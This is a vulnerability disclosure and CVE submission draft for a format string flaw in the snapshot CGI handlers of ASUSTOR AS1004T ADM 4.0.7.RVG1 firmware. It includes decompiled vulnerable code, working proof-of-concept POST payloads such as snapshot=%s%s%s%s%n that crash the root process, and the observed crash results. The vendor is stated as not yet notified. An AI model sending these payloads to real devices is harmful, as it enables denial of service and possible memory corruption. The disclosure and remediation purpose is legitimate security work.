# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 Format String (CWE-134)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: Format String (CWE-134)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A format string vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The snapshot management handlers /portal/apis/snapshot/volsnap.cgi, archsnap.cgi and iscsisnap.cgi read the request parameters "snapshot", "snapname" and "des" and pass them directly as the format argument of snprintf() with no format-string literal, for example snprintf(s, 0x21u, snapshot_param) and snprintf(v105, 0x81u, des_param). Any conversion specifier in the request value is therefore interpreted by the C library: %s and %x read values from the stack, and %n writes an integer to an address taken from the stack. Reproduction: log in as the administrator and POST /portal/apis/snapshot/volsnap.cgi?sid=<sid> with act=check&vid=0&snapshot=%s%s%s%s%n; the CGI process terminates with SIGSEGV and the web server returns HTTP 500, while the benign value snapshot=snap1 returns {"success": true, "exist": false}. The same pattern is present in several actions of the three snapshot handlers and in the "des" description field, which is formatted into a 0x81-byte buffer. The demonstrated impact is a crash of the root CGI process; the %n primitive is a controlled memory-write primitive that can lead to code execution. Proposed CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (4.9).
```

---

## Technical Disclosure

### Summary

The ADM snapshot management endpoints build snapshot names and descriptions with `snprintf()` but
use the request value itself as the format string. The three handlers `volsnap.cgi`, `archsnap.cgi`
and `iscsisnap.cgi` contain the same defective pattern in several actions (`check`, `set`, `add`,
`restore`). A value containing `%n` writes to a stack-derived address and crashes the process; `%s`
and `%x` read stack memory. The CGI processes run as root.

### Affected Product

- Vendor: ASUSTOR
- Product: AS1004T (4-bay ARM NAS, Marvell Armada 370)
- Firmware: ADM **4.0.7.RVG1** (2024-07-16), image `ARM_4.0.7.RVG1.img`,
  SHA-256 `20f3fcd0090bb50d472105add1a432ede95a5dbcdcb8c63d32089a4668b60b85`
- Components: `/usr/builtin/webman/portal/apis/snapshot/volsnap.cgi`,
  `.../snapshot/archsnap.cgi`, `.../snapshot/iscsisnap.cgi` (ARM32 EABI5, stripped)
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: uncontrolled format string (**CWE-134**)
- Entry points: `POST /portal/apis/snapshot/volsnap.cgi` and the archsnap/iscsisnap equivalents,
  actions `check`, `set`, `add`, `restore`
- Authentication: `O_CGI_AGENT::Revive_Session(agent)` (no-argument overload =
  `Revive_Session(agent, 1)`), i.e. administrator membership is required
- Vulnerable code (`volsnap.cgi`):

```c
/* act=check, main */
v23 = (const char *)O_CGI_AGENT::Get_Param((O_CGI_AGENT *)v99, "vid");
if ( v23 )
{
  strtol(v23, 0, 10);
  v24 = (const char *)O_CGI_AGENT::Get_Param((O_CGI_AGENT *)v99, "snapshot");
  if ( v24 )
  {
    snprintf(s, 0x21u, v24);          /* request value used as format string */
    ...
  }
}
```

```c
/* act=set, main */
v58 = (const char *)O_CGI_AGENT::Get_Param((O_CGI_AGENT *)v99, "snapshot");
if ( !v58 )
  goto LABEL_161;
snprintf(v80, 0x21u, v58);              /* request value used as format string */
v59 = (const char *)O_CGI_AGENT::Get_Param((O_CGI_AGENT *)v99, "snapname");
if ( !v59
  || (snprintf(v100, 0x21u, v59), ...) )
...
if ( Get_Translate_Newline_String(v61, &v69) < 0 )
...
snprintf(v105, 0x81u, v69);             /* request description used as format string */
```

The same pattern appears in `archsnap.cgi` (identical code) and `iscsisnap.cgi`, e.g.
`snprintf(s, 0x21u, Param)` with `Param = Get_Param(agent, "snapshot")`.

### Authentication Requirements and Attack Conditions

- The attacker must hold an administrator session on the ADM portal.
- Network access to the ADM HTTP/HTTPS port is required.
- No snapshot, volume or iSCSI target is needed for the `check` action: `vid` and `snapshot` are
  the only required parameters.
- The CGI processes run as root.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`.

1. Log in as the administrator and keep the session id.
2. Send the format string in the `snapshot` parameter:

   ```
   POST /portal/apis/snapshot/volsnap.cgi?sid=<sid>
   Content-Type: application/x-www-form-urlencoded

   act=check&vid=0&snapshot=%s%s%s%s%n
   ```

3. The CGI process crashes (SIGSEGV) and the web server returns HTTP 500.

Control: the same request with `snapshot=snap1` returns
`{"success": true, "exist": false}`.

The `des` parameter of the `set`/`add` actions reaches `snprintf(v105, 0x81u, des)` after newline
translation and provides the same primitive with a larger destination buffer.

### Observed Results and Evidence

In a rehosted ADM 4.0.7.RVG1 environment (original ARM CGI binaries under qemu-arm user-mode
emulation, lighttpd 1.4.58 from the same firmware), with the administrator account:

```
act=check&vid=0&snapshot=%s%s%s%s%n        -> CGI exit signal 11 (SIGSEGV), HTTP/1.1 500
act=check&vid=0&snapshot=%08x.%08x.%n      -> CGI exit signal 11 (SIGSEGV)
act=set&...&snapname=%s%s%n&des=x          -> CGI exit signal 11 (SIGSEGV)
act=check&vid=0&snapshot=snap1             -> 200 {"success": true, "exist": false}
```

A non-administrator session receives `{"success": false, "error_code": 5000}` and cannot reach the
vulnerable code.

### Security Impact

A malformed snapshot request crashes the root snapshot CGI process. Because `%n` writes to an
address read from the stack, the bug is a controlled memory-write primitive in a root process and
can be developed into code execution; `%s`/`%x` also disclose stack memory into the snapshot name
that is stored and later displayed. The demonstrated impact is denial of service of the snapshot
management service; the memory-write primitive has not been developed into code execution in this
research.

### CWE and CVSS Vector

- CWE-134: Use of Externally-Controlled Format String
- CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (4.9)

### Related CVEs / Novelty Analysis

- Searched the ASUSTOR security advisory index (AS-2021-001 through AS-2026-011) and the CVE records
  referenced from it. None describes a format string issue in the snapshot handlers. The historical
  ADM memory-safety advisories are CVE-2022-37398 (WebDAV stack overflow) and CVE-2023-30770
  (stack overflow fixed in ADM 4.0.6.RIS1 / 4.2.1.RGE2), both different components and defect
  classes.
- No public report describing a format string vulnerability in the ADM snapshot management CGI
  programs was found.

### Suggested Remediation

- Pass a literal format string: `snprintf(buf, sizeof(buf), "%s", user_value)`.
- Reject control characters and format specifiers in snapshot names and descriptions.
- Build the management CGI binaries with `-Wformat-security` and treat warnings as errors.
- Run the management CGI processes under an unprivileged service account.

### Disclosure Status

- Vendor notification: not yet sent for this report.
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
